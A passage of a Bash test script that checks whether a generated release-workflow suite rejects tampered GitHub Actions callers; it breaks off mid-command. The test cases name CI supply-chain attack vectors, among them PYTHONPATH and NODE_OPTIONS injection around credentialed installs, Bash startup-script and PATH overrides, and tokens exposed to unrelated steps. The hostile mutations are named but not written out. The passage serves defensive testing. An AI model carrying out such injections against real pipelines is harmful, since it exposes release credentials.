  "generator provenance changes the contract-pinned package set (#1717)" drift_generator_provenance_only '--only-package-dir compat'
while IFS= read -r package_directory_options; do
  expect_rejection --reason 'does not declare valid package directories in generator provenance (#1717)' \
    --pass "the generated suite rejects unsafe provenance independently of workflow stamps" \
    --fail "unsafe provenance was rejected for another reason" \
    "generator provenance alone uses an unsafe or duplicate package directory: $package_directory_options (#1717)" drift_generator_provenance_only "$package_directory_options"
done <<'EOF'
--package-dir ../compat
--only-package-dir compat --only-package-dir compat
EOF
expect_release_mode_rejection release-artifact \
  "a release-artifact release-plan step writes Bash startup script through GITHUB_ENV (#1717)" \
  add_in_place_precredential_environment_writer \
  'contains an unapproved verify step before credentialed dependency installation (#1717)'
expect_release_mode_rejection release-snapshot \
  "a release-snapshot release-plan step writes Bash startup script through GITHUB_ENV (#1717)" \
  add_in_place_precredential_environment_writer \
  'contains an unapproved verify step before credentialed dependency installation (#1717)'
expect_release_mode_rejection release-artifact \
  "a release-artifact release-plan step injects PYTHONPATH (#1717)" \
  add_precredential_pythonpath \
  'contains an unapproved verify step before credentialed dependency installation (#1717)'
expect_release_mode_rejection release-snapshot \
  "a release-snapshot release-plan step injects PYTHONPATH (#1717)" \
  add_precredential_pythonpath \
  'contains an unapproved verify step before credentialed dependency installation (#1717)'
expect_rejection --reason 'does not allowlist the credentialed dependency installation environment (#1717)' \
  --pass "the generated suite rejects NODE_OPTIONS during credentialed installation" \
  --fail "a credentialed NODE_OPTIONS mutation was rejected for another reason" \
  "credentialed dependency install preloads repository Node code (#1717)" add_install_node_options
expect_rejection --reason 'does not isolate release verification from prior lifecycle environment (#1717)' \
  --pass "the generated suite rejects an npm script-shell override" \
  --fail "an npm script-shell override was rejected for another reason" \
  "release verifier overrides npm script shell (#1717)" replace_verification_script_shell
expect_rejection --reason 'does not isolate release verification from prior lifecycle environment (#1717)' \
  --pass "the generated suite rejects a Bash startup script override" \
  --fail "a Bash startup script override was rejected for another reason" \
  "release verifier inherits Bash startup script (#1717)" replace_verification_bash_env
# The retention window reaches the verification hook only through the pinned
# step env and the pinned run_clean allowlist; each must fail on its own.
expect_rejection --reason 'does not isolate release verification from prior lifecycle environment (#1717)' \
  --pass "the generated suite rejects a verify step without the retention window" \
  --fail "a dropped retention window was rejected for another reason" \
  "release verifier without the retention window" edit_verification_retention_window drop-env
expect_rejection --reason 'does not isolate release verification from prior lifecycle environment (#1717)' \
  --pass "the generated suite rejects a retention default the retention jobs do not use" \
  --fail "a re-defaulted retention window was rejected for another reason" \
  "release verifier with a different retention default" edit_verification_retention_window redefault
expect_rejection --reason 'does not match the approved release verification script (#1717)' \
  --pass "the generated suite rejects a clean environment that withholds the retention window" \
  --fail "a withheld retention window was rejected for another reason" \
  "release verifier that withholds the retention window from the hook" edit_verification_retention_window drop-forward
expect_rejection --reason 'does not carry the stamped-version warning inside the generated header before `on:` (#862)' \
  --pass "the shadowed warning is rejected for leaving generated header" \
  --fail "the shadowed warning failed for another reason" \
  "stamped-version warning text shadowed outside generated header (#862)" shadow_stamped_version_header
expect_rejection --reason 'does not match the approved release verification script (#1717)' \
  --pass "the generated suite rejects a changed verification script by its approved-script pin" \
  --fail "the changed verification script was rejected for another reason" \
  "a modified release-verification failure diagnostic (#1717)" noop_stamped_version_diagnostic
expect_rejection --reason "exposes a GitHub or package secret beyond approved acquisition and restart-safe state" "an unrelated release step exposed to private-package auth (#569)" expose_private_token_to_unrelated_step
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a release caller reachable by a push to main" add_push_trigger
expect_rejection --reason "does not call the snapshot workflow at the pin" "a release caller on a mutable reusable ref" unpin_release_ref
expect_rejection --reason "passes a contract_ref that differs from its changelog-release.yml pin" "a release caller whose contract_ref drifts from its uses pin" drift_release_contract_ref
expect_rejection --reason "does not use Node 24 consistently" "a release caller whose Node version became Renovate-visible" expose_node_version_to_renovate
expect_rejection --reason ".github/workflows/release.yml declares 0 generator-mode headers" "a hand-written release caller with no generator provenance" strip_release_provenance
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: trigger mapping must use" "a push: trigger hidden in a flow-style on:" add_flow_style_push_trigger
for equivalent in on '"on"' true True TRUE yes Yes YES; do
  expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: duplicate YAML-equivalent" "a duplicate YAML-equivalent $equivalent trigger key (#1070)" \
    duplicate_equivalent_trigger "$equivalent"
done
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML tag, anchor or alias" "an aliased release trigger mapping (#1070)" add_trigger_alias
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML tag, anchor or alias" "a merged release trigger mapping (#1070)" add_trigger_merge_key
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "duplicate quoted and plain workflow_dispatch keys (#1070)" duplicate_dispatch_trigger
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML tag, anchor or alias" "a workflow_dispatch value alias (#1070)" alias_dispatch_schema
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML tag, anchor or alias" "an anchored workflow_dispatch mapping (#1070)" anchor_dispatch_schema
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a flow-style workflow_dispatch input mapping (#1070)" flow_dispatch_schema
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML tag, anchor or alias" "an explicitly tagged workflow_dispatch mapping (#1070)" tag_dispatch_schema
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a duplicate nested dispatch input key (#1070)" duplicate_nested_input_key
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "an unexpected dispatch input (#1070)" add_unknown_dispatch_input
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a changed required dispatch-input shape (#1070)" change_dispatch_input_shape
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML document marker or directive at" "a YAML directive (#1070)" add_yaml_directive
expect_rejection --reason "uses YAML the release-shape check cannot read: a YAML document marker or directive at" "a second YAML document (#1070)" add_second_yaml_document
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "malformed nested trigger indentation (#1070)" malform_nested_trigger_indent
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a scalar changed through a trailing comment (#1070)" add_trigger_scalar_comment
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: malformed mapping entry" "a malformed top-level release trigger mapping (#1070)" malform_trigger_mapping
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a release caller exposed as a reusable workflow_call" add_workflow_call_trigger
expect_rejection --reason "has an ambiguous or malformed top-level trigger mapping: workflow_dispatch input schema" "a release caller fired by a release: event" add_release_trigger
expect_rejection --reason "does not pass the private-dependency token to node-release.yml" "an install credential inherited from a job-level env:" install_token_from_job_env
expect_rejection --reason "has no pinned package-directory selection" "a release caller under any other filename (#463, #464)" rename_release_caller

# ...and the renamed caller must be rejected for its real defect, not merely for
# no longer being called release.yml. A checker that only notices the name would
# pass the identical file back under its old one.
sync_last_rejection
grep -q 'publish-package.yml' "$tmproot/run.out" \
  && pass "the renamed release caller is checked under the name it actually has" \
  || fail "the renamed caller's rejection never names it: $(tail -2 "$tmproot/run.out")"

# The shape ~21 repositories carry today. If the emitted suite accepted it,
# regenerating would change nothing an adopter could observe.
legacy_release="$tmproot/adopter-legacy-release"
if caller_case_prepare "$(basename "$legacy_release")" owner_54; then
  build_adopter "$legacy_release" legacy
fi
schedule_adopter_script "$legacy_release" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted the hand-copied verjson-payments release shape"
else
  pass "emitted suite rejects the hand-copied verjson-payments release shape"
fi
SCHED_SCRIPT
)"
# The set-level atomicity verdict runs before every per-member assertion and is
# fatal, so it is what a legacy release.yml now hits first: a hand-copied file
# declares no generator-mode header at all. That is the correct diagnosis --
# regenerating the member is the fix for every defect the per-member assertions
# would have found in it -- but the remedy must name all three modes that write
# release.yml. ~21 repositories carry this shape and they do not all want
# release-node: telling every one of them to run it would publish npm packages
# from repositories that publish GitHub Release assets, or nothing at all.
#
# Nothing here declares a mode, so this finding must say the mode is unresolved
# and list every mode that can write release.yml. Repair guidance is prose-only
# for every member because the checker cannot reconstruct caller-specific flags.
# Anchored on the arm's own wording rather than sliced out of a pipe with
# `head`: a hand-copied release.yml declares no generator-mode header, so this
# matches exactly one line, and a pipe-fed early-exiting consumer would kill the
# producer on SIGPIPE under pipefail (#1430/#1445).
sync_last_rejection
legacy_release_finding="$(grep -F '.github/workflows/release.yml declares' "$tmproot/run.out")"
sync_last_rejection
{ grep -qF 'possible modes are release-node, release-artifact, release-snapshot' <<<"$legacy_release_finding" \
  && grep -qF 'release-artifact publishes GitHub Release assets' "$tmproot/run.out" \
  && grep -qF 'release-snapshot publishes nothing from the release workflow' "$tmproot/run.out" \
  && ! grep -qF '>' <<<"$legacy_release_finding"; } \
  && pass "the legacy release shape names every possible mode and gives prose-only guidance" \
  || fail "the legacy release rejection names no remedy, names only one mode, or carries a truncating redirect: ${legacy_release_finding:-$(tail -2 "$tmproot/run.out")}"

# The counterpart. docs/changelog/README.md tells adopters to write exactly this
# comment next to a correct wiring, so a guard matching the raw line would break
# the build of everyone who followed the documentation.
commented="$tmproot/adopter-commented"
if caller_case_prepare "$(basename "$commented")" owner_55; then
  build_adopter "$commented"
  sed -i 's|^      release_environment:|      # ORG_ADMIN_TOKEN and push_token are retired by ADR 0099.\n      release_environment:|' \
    "$commented/.github/workflows/release.yml"
fi
schedule_adopter_script "$commented" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite ignores retired-token names in comments"
else
  fail "emitted suite treated a comment as credential wiring: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# A quoted title is the correct spelling, not a tolerated one, so the emitted
# suite has to read it the way the engine does. Both quote styles, because the
# unquoting rule branches on which quote opened the scalar and a parser can be
# right about one of them.
quoted="$tmproot/adopter-quoted"
if caller_case_prepare "$(basename "$quoted")" owner_56; then
  build_adopter "$quoted"
  cat >"$quoted/NEXT/2026-08-02-issue-8-quoted.md" <<'FRAGMENT'
---
date: 2026-08-02
issue: 8
title: "feat(caller): a double-quoted title"
---

The lead paragraph, which is what a release note carries.

## Why

The argument beneath it, which a release note does not.
FRAGMENT
  git -C "$quoted" add -A >/dev/null 2>&1
  git -C "$quoted" -c user.email=t@t -c user.name=t commit -qm quoted >/dev/null 2>&1
fi
schedule_adopter_script "$quoted" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts the quoted titles YAML requires of conventional commits"
else
  fail "emitted suite rejected a quoted title: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

commit_fixture() {
  # commit_fixture <dir> <message>
  git -C "$1" add -A >/dev/null 2>&1
  git -C "$1" -c user.email=t@t -c user.name=t commit -qm "$2" >/dev/null 2>&1
}

# `refs:` is in KNOWN_KEYS and exists so several entries can link an issue while
# only one owns it (#316). The renderer appends `; refs #n` after the back-link,
# but the emitted assertion anchored `_$` directly after the issue number, so the
# one combination the contract validates and renders correctly was rejected by
# the generated test — which adopters wire into `npm test` and may not edit (#461).
refs_adopter="$tmproot/adopter-refs"
if caller_case_prepare "$(basename "$refs_adopter")" owner_57; then
  ensure_refs_adopter
fi
schedule_adopter_script "$refs_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts an issue-form fragment carrying refs (#461)"
else
  fail "emitted suite rejected a refs: fragment: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
refs_released="$tmproot/adopter-refs-released"
if caller_case_prepare "$(basename "$refs_released")" owner_58; then
  ensure_refs_adopter
  cp -a "$refs_adopter" "$refs_released"
  python3 "$contract_src" release --repo-root "$refs_released" --version v1.0.0 >/dev/null 2>&1
fi
schedule_adopter_script "$refs_released" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite still accepts refs metadata after the exact release path"
else
  fail "emitted suite rejects refs metadata after release: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# Two refs, because one leaves the repeated group in the pattern unproven.
multi_refs="$tmproot/adopter-refs-multi"
if caller_case_prepare "$(basename "$multi_refs")" owner_59; then
  build_adopter "$multi_refs"
  cat >"$multi_refs/NEXT/2026-08-04-issue-6-multi-refs.md" <<'FRAGMENT'
---
date: 2026-08-04
issue: 6
refs: 16, 22
title: 'fix(caller): an entry that links two other issues'
---

Body.
FRAGMENT
  commit_fixture "$multi_refs" multi-refs
fi
schedule_adopter_script "$multi_refs" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts a fragment refs-ing several issues (#461)"
else
  fail "emitted suite rejected a multi-ref fragment: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# Widening the pattern to accept `refs` is only safe if it can still fail. Nothing
# an adopter writes can produce a back-link that disagrees with its own fragment —
# the engine derives both — so the mutation is applied to the rendered OUTPUT: the
# generated renderer keeps its pin and its delegation, and only what it prints is
# corrupted. Without this, every case above would pass against `.*`.
corrupt_render() {
  # corrupt_render <dir> <sed-script>
  RENDERER="$1/scripts/render-next.sh" MUTATION="$2" python3 - <<'PY'
import os
import shlex

path = os.environ["RENDERER"]
tail = 'exec python3 "$contract" "${args[@]}"\n'
text = open(path, encoding="utf-8").read()
if not text.endswith(tail):
    raise SystemExit("generated renderer no longer ends with the render exec")
piped = tail.rstrip("\n") + " | sed " + shlex.quote(os.environ["MUTATION"]) + "\n"
open(path, "w", encoding="utf-8").write(text[: -len(tail)] + piped)
PY
}

expect_backlink_rejection() {
  # expect_backlink_rejection <label> <sed-script>
  local label="$1" dir
  reject_seq=$((reject_seq + 1))
  dir="$tmproot/backlink-$reject_seq"
  if caller_case_prepare "$(basename "$dir")"; then
    ensure_refs_adopter
    build_adopter "$dir"
    cp "$refs_adopter/NEXT/2026-08-03-issue-5-refs.md" "$dir/NEXT/"
    commit_fixture "$dir" backlink
    corrupt_render "$dir" "$2"
  fi
  schedule_adopter_script "$dir" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted $label"
elif grep -q 'back-link missing from the rendered log' "$ADOPTER_LOG"; then
  pass "emitted suite rejects $label"
else
  fail "$label failed for another reason: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
}

expect_backlink_rejection "a rendered back-link naming the wrong issue" 's/issue #5;/issue #55;/'
expect_backlink_rejection "a rendered back-link carrying the wrong date" 's/^_Date: 2026-08-03;/_Date: 2026-08-13;/'
expect_backlink_rejection "text appended after the back-link's closing underscore" 's/refs #16_$/refs #16_ and more/'
expect_backlink_rejection "an unrecognised suffix in place of refs" 's/; refs #16_/; notes #16_/'
expect_backlink_rejection "a declared refs linkage the render dropped" 's/; refs #16_/_/'

# A validator may reject the first malformed back-link while rendered output is
# still much larger than a pipe buffer. The generated suite must report that
# policy diagnostic, never a producer-side Broken pipe made fatal by pipefail.
large_backlink="$tmproot/backlink-large"
build_adopter "$large_backlink"
ensure_refs_adopter
cp "$refs_adopter/NEXT/2026-08-03-issue-5-refs.md" "$large_backlink/NEXT/"
python3 - "$large_backlink/NEXT/2026-08-03-issue-5-refs.md" <<'PY'
import sys
from pathlib import Path

path = Path(sys.argv[1])
path.write_text(path.read_text(encoding="utf-8") + ("rendered padding\n" * 32768), encoding="utf-8")
PY
commit_fixture "$large_backlink" large-backlink
corrupt_render "$large_backlink" 's/issue #5;/issue #55;/'
for attempt in 1 2 3 4 5; do
  if run_adopter "$large_backlink"; then
    fail "large rendered back-link mutation was accepted on attempt $attempt"
sync_last_rejection
  elif grep -q 'back-link missing from the rendered log' "$tmproot/run.out" \
       && ! grep -qi 'broken pipe' "$tmproot/run.out"; then
    pass "large rendered rejection reports the intended diagnostic on attempt $attempt"
  else
sync_last_rejection
    fail "large rendered rejection raced into another failure on attempt $attempt: $(tail -2 "$tmproot/run.out")"
  fi
done

# The released form is what an author is asked to read before merge, and under
# ADR 0059 it is the form that can never be corrected afterwards. A renderer that
# cannot produce it leaves only "skip the review" or "edit a generated artifact",
# and the contract forbids the second (#443).
# shellcheck disable=SC2034 # read by the assertion body evaluated below
released_out="$tmproot/as-released.out"
fixture_owned_here owner_56 <<'FIXTURE_OWNER'
if (cd "$quoted" && ./scripts/render-next.sh --as-released) >"$released_out" 2>&1; then
  pass "the generated renderer accepts --as-released"
else
  fail "the generated renderer rejected --as-released: $(head -1 "$released_out")"
fi
FIXTURE_OWNER

# Distinguishes pass-through from a flag that is merely tolerated and dropped:
# the released form omits everything after the lead paragraph.
fixture_owned_here owner_56 <<'FIXTURE_OWNER'
if grep -q '^## feat(caller): a double-quoted title$' "$released_out" \
  && grep -q '^The lead paragraph, which is what a release note carries\.$' "$released_out" \
  && ! grep -q '^## Why$' "$released_out"; then
  pass "--as-released renders the release note, not the whole diary"
else
  fail "--as-released did not change the output; the flag is being swallowed"
fi

cat >"$quoted/NEXT/2026-08-07-issue-390-python-stream.md" <<'FRAGMENT'
---
date: 2026-08-07
issue: 390
component: python
title: Python stream
---

Python-only release note.
FRAGMENT
commit_fixture "$quoted" component
FIXTURE_OWNER
# shellcheck disable=SC2034 # read by the assertion body evaluated below
component_out="$tmproot/component.out"
fixture_owned_here owner_56 <<'FIXTURE_OWNER'
if (cd "$quoted" && ./scripts/render-next.sh --component python) \
    >"$component_out" 2>&1 \
    && grep -q '^## Python stream$' "$component_out" \
    && ! grep -q '^## feat(caller): a double-quoted title$' "$component_out"; then
  pass "the generated renderer selects exactly one explicit component stream"
else
  fail "the generated renderer does not isolate an explicit component stream"
fi
FIXTURE_OWNER

# Still a renderer, not a front end to a pinned engine: anything else is refused
# so a caller cannot reach subcommands the contract does not sanction.
# Forwarded, the engine's own argument parser would refuse it too, so only the
# renderer's exit 2 and its own line show the renderer refused it.
# shellcheck disable=SC2034 # read by the assertion body evaluated below
renderer_refusal_err="$tmproot/renderer-refusal.err"
# shellcheck disable=SC2034 # read by the assertion body evaluated below
renderer_refusal_status=0
fixture_owned_here owner_56 <<'FIXTURE_OWNER'
(cd "$quoted" && ./scripts/render-next.sh release --version v9.9.9) >/dev/null 2>"$renderer_refusal_err" \
  || renderer_refusal_status=$?
if [ "$renderer_refusal_status" -eq 0 ]; then
  fail "the generated renderer forwarded an unsanctioned argument"
elif [ "$renderer_refusal_status" -eq 2 ] \
  && [ "$(cat "$renderer_refusal_err")" = "render-next: unexpected argument 'release'" ]; then
  pass "the generated renderer still refuses arguments outside its render flags"
else
  fail "the generated renderer's refusal of an unsanctioned argument is not its own (exit $renderer_refusal_status): $(head -c 300 "$renderer_refusal_err" | tr '\n' ' ')"
fi
FIXTURE_OWNER

# Only reachable after a release, so it needs a released fixture.
edited="$tmproot/adopter-edited"
if caller_case_prepare "$(basename "$edited")" owner_60; then
  build_adopter "$edited"
  python3 "$contract_src" release --repo-root "$edited" --version v1.0.0 >/dev/null 2>&1
  printf '\nhand-written addition\n' >>"$edited/CHANGELOG.md"
fi
schedule_adopter_script "$edited" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'CHANGELOG.md was hand-edited; it must equal the rendered released snapshots' \
  "emitted suite rejects a hand-edited CHANGELOG.md" \
  "emitted suite accepted a hand-edited CHANGELOG.md"
SCHED_SCRIPT
)"

# Generation is fail-closed on an unresolvable ref: emitting a caller whose engine
# cannot be verified would hand adopters a contract that only looks pinned.
gen_err="$(mktemp)"
if "$gen" renderer "$unresolvable_sha" >/dev/null 2>"$gen_err"; then
  fail "generator emitted a caller for a ref whose engine it could not read"
elif grep -q "cannot resolve" "$gen_err"; then
  pass "generating for an unresolvable ref fails closed with a stated cause"
else
  fail "generation failed for an unstated reason: $(cat "$gen_err")"
fi
rm -f "$gen_err"

# --------------------------------------------------------------------------
# release-artifact (#975): a non-npm release caller for adopters that ship
# GitHub Release assets (e.g. Electron installers) instead of a package.
# --------------------------------------------------------------------------

expect_generator_refusal 'release-artifact requires at least one --build-runner' \
  "release-artifact requires at least one --build-runner" \
  "release-artifact accepted generation with no --build-runner" \
  release-artifact "$sha"

# One message covers every runner selector the check refuses.
build_runner_refusal='--build-runner must be a literal label or an exact ADR 0103 fromJSON(vars.CI_LANE_TRUSTED_MACOS|WINDOWS) expression'
expect_generator_refusal "$build_runner_refusal" \
  "release-artifact rejects a --build-runner value that is not a bare label" \
  "release-artifact accepted a --build-runner value that is not a bare label" \
  release-artifact "$sha" --build-runner 'not a label'

expect_generator_refusal "$build_runner_refusal" \
  "release-artifact rejects variable names that omit the required expression" \
  "release-artifact accepted a silent variable-name runner literal" \
  release-artifact "$sha" --build-runner 'vars.CI_LANE_TRUSTED_MACOS'

lane_expression='${{ fromJSON(vars.CI_LANE_TRUSTED_MACOS) }}'
windows_lane_expression='${{ fromJSON(vars.CI_LANE_TRUSTED_WINDOWS) }}'
if bash "$gen" release-artifact "$sha" --build-runner "$lane_expression" >/dev/null 2>&1; then
  pass "release-artifact accepts the exact ADR 0103 macOS lane expression"
else
  # `fail` is suspended between cases, so a rejected generation would vanish
  # and the shard would stay green (#1983).
  echo "FAIL - release-artifact rejected the exact ADR 0103 macOS lane expression"
  exit 1
fi
for forbidden_metered_literal in macos-14 windows-2022; do
  expect_generator_refusal "$build_runner_refusal" \
    "release-artifact rejects literal metered selector: $forbidden_metered_literal" \
    "release-artifact accepted literal metered selector: $forbidden_metered_literal" \
    release-artifact "$sha" --build-runner "$forbidden_metered_literal"
done

if bash "$gen" release-artifact "$sha" --build-runner ubuntu-24.04 --node-version 22 \
    >/dev/null 2>&1; then
  pass "release-artifact accepts the same --node-version/--scope knobs as release-node"
else
  echo "FAIL - release-artifact rejected a validated --node-version"
  exit 1
fi

expect_generator_refusal '--build-runner is accepted only by release-artifact and contract-test' \
  "release-node rejects --build-runner" \
  "release-node accepted --build-runner, a release-artifact-only flag" \
  release-node "$sha" --build-runner ubuntu-24.04

expect_generator_refusal '--approved-internal-package is accepted only by release-artifact and contract-test' \
  "private acquisition policy is release-artifact-only" \
  "release-node accepted release-artifact private acquisition policy" \
  release-node "$sha" --approved-internal-package @verjson/ai
for invalid_package in '@Verjson/ai' '@verjson/AI' '@other/ai' '@verjson/ai@latest'; do
  expect_generator_refusal '--approved-internal-package must be an exact lowercase @verjson package name' \
    "release-artifact rejects invalid approved package: $invalid_package" \
    "release-artifact accepted invalid approved package: $invalid_package" \
    release-artifact "$sha" --build-runner ubuntu-24.04 --approved-internal-package "$invalid_package"
done

read_generated_fixture artifact_release release-artifact "$sha" \
  --build-runner ubuntu-24.04 --build-runner self-hosted-release

grep -qF "gen-changelog-caller.sh release-artifact $sha --build-runner ubuntu-24.04 --build-runner self-hosted-release" \
  <<<"$artifact_release" \
  && pass "release-artifact records its exact regeneration command, including build runners" \
  || fail "release-artifact does not record a regenerable provenance comment"
grep -qE '^  build:$' <<<"$artifact_release" \
  && grep -qE '^  publish:$' <<<"$artifact_release" \
  && ! grep -q 'uses:.*node-release\.yml' <<<"$artifact_release" \
  && pass "release-artifact replaces node-release.yml with a build+publish pair" \
  || fail "release-artifact did not emit the expected build/publish shape"
grep -qF -- "- os: 'ubuntu-24.04'" <<<"$artifact_release" \
  && grep -qF -- "- os: 'self-hosted-release'" <<<"$artifact_release" \
  && pass "release-artifact's build matrix carries exactly the declared runner labels" \
  || fail "release-artifact's build matrix does not match --build-runner"

read_generated_fixture private_artifact_release release-artifact "$sha" \
  --build-runner "$lane_expression" --build-runner "$windows_lane_expression" \
  --approved-internal-package @verjson/ai --approved-internal-package @verjson/ai-gguf
grep -qF 'acquire-private-dependencies:' <<<"$private_artifact_release" \
  && grep -qF 'permissions:' <<<"$private_artifact_release" \
  && grep -qF 'packages: read' <<<"$private_artifact_release" \
  && grep -qF 'timeout-minutes: 45' <<<"$private_artifact_release" \
  && grep -qF 'npm ci --ignore-scripts --prefer-offline --audit=false --fund=false' <<<"$private_artifact_release" \
  && grep -qF 'bash .verjson-npm-acquisition-contract/scripts/npm-private-acquisition.sh' <<<"$private_artifact_release" \
  && grep -qF 'fail-on-cache-miss: true' <<<"$private_artifact_release" \
  && grep -qF "APPROVED_INTERNAL_PACKAGES: '@verjson/ai,@verjson/ai-gguf'" <<<"$private_artifact_release" \
  && pass "release-artifact separates approved private acquisition from credentialless build hooks" \
  || fail "release-artifact omitted the bounded private dependency handoff"
build_slice="$(awk '/^  build:/{seen=1} /^  publish:/{seen=0} seen' <<<"$private_artifact_release")"
! grep -qE 'secrets\b' <<<"$build_slice" \
  && grep -qF "NODE_AUTH_TOKEN: ''" <<<"$build_slice" \
  && pass "private release build hooks receive restored dependencies without secret context" \
  || fail "private release build hook can observe credential context"

build_artifact_adopter() {
  # A non-npm adopter: same verify/snapshot shape as build_adopter's default,
  # but release-artifact for publication and a release-build.sh hook per #975.
  local dir="$1"
  mkdir -p "$dir/NEXT" "$dir/scripts" "$dir/.github/workflows"
  write_generated_fixture "$dir/.github/CODEOWNERS" codeowners "$sha"
  write_generated_fixture "$dir/scripts/render-next.sh" renderer "$sha"
  write_generated_fixture "$dir/.github/workflows/changelog.yml" workflow "$sha"
  write_generated_fixture "$dir/.github/workflows/changelog-contract.yml" pr-gate "$sha"
  cp "$emitted" "$dir/scripts/changelog-contract.test.sh"
  chmod +x "$dir/scripts/render-next.sh" "$dir/scripts/changelog-contract.test.sh"
  write_generated_fixture "$dir/.github/workflows/release.yml" \
    release-artifact "$sha" --build-runner ubuntu-24.04 --build-runner self-hosted-release
  printf '%s\n' '#!/usr/bin/env bash' 'set -euo pipefail' 'mkdir -p "$2"' \
    'echo built >"$2/artifact-$1.bin"' >"$dir/scripts/release-build.sh"
  chmod +x "$dir/scripts/release-build.sh"
  cat >"$dir/NEXT/2026-08-01-issue-975-first.md" <<'FRAGMENT'
---
date: 2026-08-01
issue: 975
title: 'fix(caller): first artifact entry'
---

Body.
FRAGMENT
  git -C "$dir" init -q
  git -C "$dir" config user.name Test
  git -C "$dir" config user.email test@example.com
  git -C "$dir" add -A
  git -C "$dir" commit -qm initial
}

artifact_adopter="$tmproot/adopter-artifact"
if caller_case_prepare "$(basename "$artifact_adopter")" owner_61; then
  ensure_artifact_adopter
fi
schedule_adopter_script "$artifact_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts a generated release-artifact caller"
else
  fail "emitted suite rejects a generated release-artifact caller: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
assert_mutable_verification_path_rejected "$artifact_adopter" release-artifact artifact-mutable-path
assert_release_path_mutation_rejected "$artifact_adopter" release-artifact artifact-capture-path-override \
  add_capture_path_override 'overrides the runner-managed PATH before release verification (#1717)'
assert_release_path_mutation_rejected "$artifact_adopter" release-artifact artifact-job-path-override \
  add_verify_job_path_override 'overrides the runner-managed PATH before release verification (#1717)'
assert_release_path_mutation_rejected "$artifact_adopter" release-artifact artifact-late-path-capture \
  move_capture_after_lifecycle_scripts 'does not capture trusted release verification runtime inputs (#1717)'

private_artifact_adopter="$tmproot/adopter-artifact-private"
if caller_case_prepare "$(basename "$private_artifact_adopter")" owner_62; then
  ensure_private_artifact_adopter
fi
schedule_adopter_script "$private_artifact_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts credential-separated private release acquisition"
else
  fail "emitted suite rejects canonical private release acquisition: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

unbound_build_adopter="$tmproot/adopter-artifact-unbound-build"
if caller_case_prepare "$(basename "$unbound_build_adopter")" owner_63; then
  ensure_artifact_adopter
  cp -a "$artifact_adopter" "$unbound_build_adopter"
  python3 - "$unbound_build_adopter/.github/workflows/release.yml" <<'PY'
from pathlib import Path
import sys

path = Path(sys.argv[1])
source = path.read_text()
binding = '    runs-on: ${{ matrix.os }}'
assert source.count(binding) == 1
path.write_text(source.replace(binding, "    # runs-on: ${{ matrix.os }}\n    runs-on: 'general'", 1))
PY
fi
schedule_adopter_script "$unbound_build_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'release.yml build job does not run on its approved OS matrix' \
  "emitted suite rejects a build job detached from its approved OS matrix" \
  "emitted suite accepts a build job detached from its approved OS matrix"
SCHED_SCRIPT
)"

unbound_acquisition_adopter="$tmproot/adopter-artifact-unbound-acquisition"
if caller_case_prepare "$(basename "$unbound_acquisition_adopter")" owner_64; then
  ensure_private_artifact_adopter
  cp -a "$private_artifact_adopter" "$unbound_acquisition_adopter"
  python3 - "$unbound_acquisition_adopter/.github/workflows/release.yml" <<'PY'
from pathlib import Path
import sys

path = Path(sys.argv[1])
source = path.read_text()
binding = '    runs-on: ${{ matrix.os }}'
assert source.count(binding) == 2
path.write_text(source.replace(binding, "    # runs-on: ${{ matrix.os }}\n    runs-on: 'general'", 1))
PY
fi
schedule_adopter_script "$unbound_acquisition_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'release.yml acquisition job does not run on its approved OS matrix' \
  "emitted suite rejects acquisition detached from its approved OS matrix" \
  "emitted suite accepts acquisition detached from its approved OS matrix"
SCHED_SCRIPT
)"

sync_last_rejection
fixture_owned_here owner_62 <<'FIXTURE_OWNER'
if python3 "$repo_root/scripts/ci-gate/hosted-selector-policy.py" \
